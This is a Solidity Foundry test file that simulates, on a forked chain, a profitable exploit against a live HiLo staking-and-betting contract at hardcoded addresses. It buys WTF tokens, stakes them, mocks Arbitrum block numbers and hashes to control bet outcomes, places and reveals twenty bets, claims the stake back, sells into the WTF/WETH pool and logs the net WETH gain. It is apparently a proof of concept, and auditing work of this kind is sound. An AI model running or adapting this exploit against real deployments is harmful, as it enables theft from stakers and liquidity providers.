// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";

interface IArbSys2 { function arbBlockNumber() external view returns (uint256); function arbBlockHash(uint256) external view returns (bytes32); }
interface IERC20R {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IWETH is IERC20R { function deposit() external payable; function withdraw(uint256) external; }
interface IPoolR {
    function swap(address recipient, bool zeroForOne, int256 amountSpecified, uint160 sqrtPriceLimitX96, bytes calldata data)
        external returns (int256 amount0, int256 amount1);
}
interface IHiLoR {
    function stake(uint256) external;
    function requestUnstake(uint256) external;
    function claimUnstake() external returns (uint256);
    function start(uint256) external returns (uint256);
    function reveal(uint256) external returns (uint256);
    function settleExpired(uint256) external;
    function availableLiquidity() external view returns (uint256);
    function stakerShares(address) external view returns (uint256);
}

/// @notice Full live-state round trip on a fork: WETH -> buy WTF -> exploit -> sell WTF -> WETH.
/// Demonstrates realizable WETH net after pool fees/slippage (before any bridge or gas).
contract RoundTrip is Test {
    IPoolR constant POOL = IPoolR(0x8c0C346DB1fC61C710e45fe50A767a50febee776);
    IWETH constant WETH = IWETH(0x0Bd7D308f8E1639FAb988df18A8011f41EAcAD73);
    IERC20R constant WTF = IERC20R(0x334eCF7C48AF13c035d17856f980699Aa76f47fd);
    IHiLoR constant GAME = IHiLoR(0x7Fa82e87c6b72c323aA60E215376450A30536d61);
    address constant ARB = address(0x64);
    uint256 constant PIN = 145888100;
    uint160 constant MIN_SQRT = 4295128740;
    uint160 constant MAX_SQRT = 1461446703485210103287273052203988822378723970340;
    uint256 constant N_BETS = 20;

    receive() external payable {}

    function _setL2(uint256 n) internal {
        vm.clearMockedCalls();
        vm.mockCall(ARB, abi.encodeWithSelector(IArbSys2.arbBlockNumber.selector), abi.encode(n));
        vm.mockCall(ARB, abi.encodeWithSelector(IArbSys2.arbBlockHash.selector, PIN + 2), abi.encode(bytes32(uint256(0x1234567890))));
    }

    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata) external {
        require(msg.sender == address(POOL), "bad caller");
        if (amount0Delta > 0) require(WETH.transfer(address(POOL), uint256(amount0Delta)), "weth pay");
        if (amount1Delta > 0) require(WTF.transfer(address(POOL), uint256(amount1Delta)), "wtf pay");
    }

    function _swap(bool zeroForOne, uint256 amountIn, uint160 limit) internal returns (uint256 outToken1Or0) {
        uint256 b0 = WETH.balanceOf(address(this));
        uint256 b1 = WTF.balanceOf(address(this));
        POOL.swap(address(this), zeroForOne, int256(amountIn), limit, "");
        if (zeroForOne) return WTF.balanceOf(address(this)) - b1;
        else return WETH.balanceOf(address(this)) - b0;
    }

    function test_full_round_trip_fresh_pin() public {
        vm.createSelectFork(vm.envString("RPC_URL"), PIN);
        _setL2(PIN);

        // Treasury funds 0.01 ETH (models ETH -> WETH on Robinhood Chain, no bridge modeled here).
        vm.deal(address(this), 0.01 ether);
        WETH.deposit{value: 0.01 ether}();
        uint256 wethStart = WETH.balanceOf(address(this));

        // Buy WTF with env BUY_WETH (default 0.005 WETH ~4.9M WTF; minimum ~0.0037 WETH for A+B).
        uint256 wethSpent = vm.envOr("BUY_WETH", uint256(0.005 ether));
        uint256 wtfBought = _swap(true, wethSpent, MIN_SQRT);
        emit log_named_uint("wethSpent", wethSpent);
        emit log_named_uint("wtfBought", wtfBought);
        require(wtfBought >= 3_603_737 ether, "not enough WTF bought");

        // Run exploit with A = 2,000,000 WTF, 20 bets.
        uint256 A = 2_000_000 ether;
        WTF.approve(address(GAME), type(uint256).max);
        GAME.stake(A);
        uint256 shares = GAME.stakerShares(address(this));
        uint256[] memory ids = new uint256[](N_BETS);
        for (uint256 i = 0; i < N_BETS; ++i) {
            uint256 b = (GAME.availableLiquidity() * 199) / 10000;
            ids[i] = GAME.start(b);
        }
        _setL2(PIN + 3);
        for (uint256 i = 0; i < N_BETS; ++i) GAME.reveal(ids[i]);
        GAME.requestUnstake(shares);
        _setL2(PIN + 3 + 244);
        uint256 claimed = GAME.claimUnstake();
        _setL2(PIN + 3 + 36010);
        GAME.settleExpired(100);
        uint256 wtfAfterExploit = WTF.balanceOf(address(this));
        emit log_named_uint("claimed", claimed);
        emit log_named_uint("wtfBeforeSell", wtfAfterExploit);

        // Sell ALL WTF back into the only WTF pool.
        uint256 wethOut = _swap(false, wtfAfterExploit, MAX_SQRT);
        uint256 wethEnd = WETH.balanceOf(address(this));
        emit log_named_uint("wethOutSell", wethOut);
        emit log_named_uint("wethOutLeftInWallet", WETH.balanceOf(address(this)) - wethOut);
        emit log_named_uint("wtfResidualAfterSell", WTF.balanceOf(address(this)));
        emit log_named_uint("wethStart", wethStart);
        emit log_named_uint("wethEnd", wethEnd);
        int256 net = int256(wethEnd) - int256(wethStart);
        emit log_named_int("net_weth_wei", net);
        // Pool WETH after
        emit log_named_uint("pool_weth_after", WETH.balanceOf(address(POOL)));
    }
}
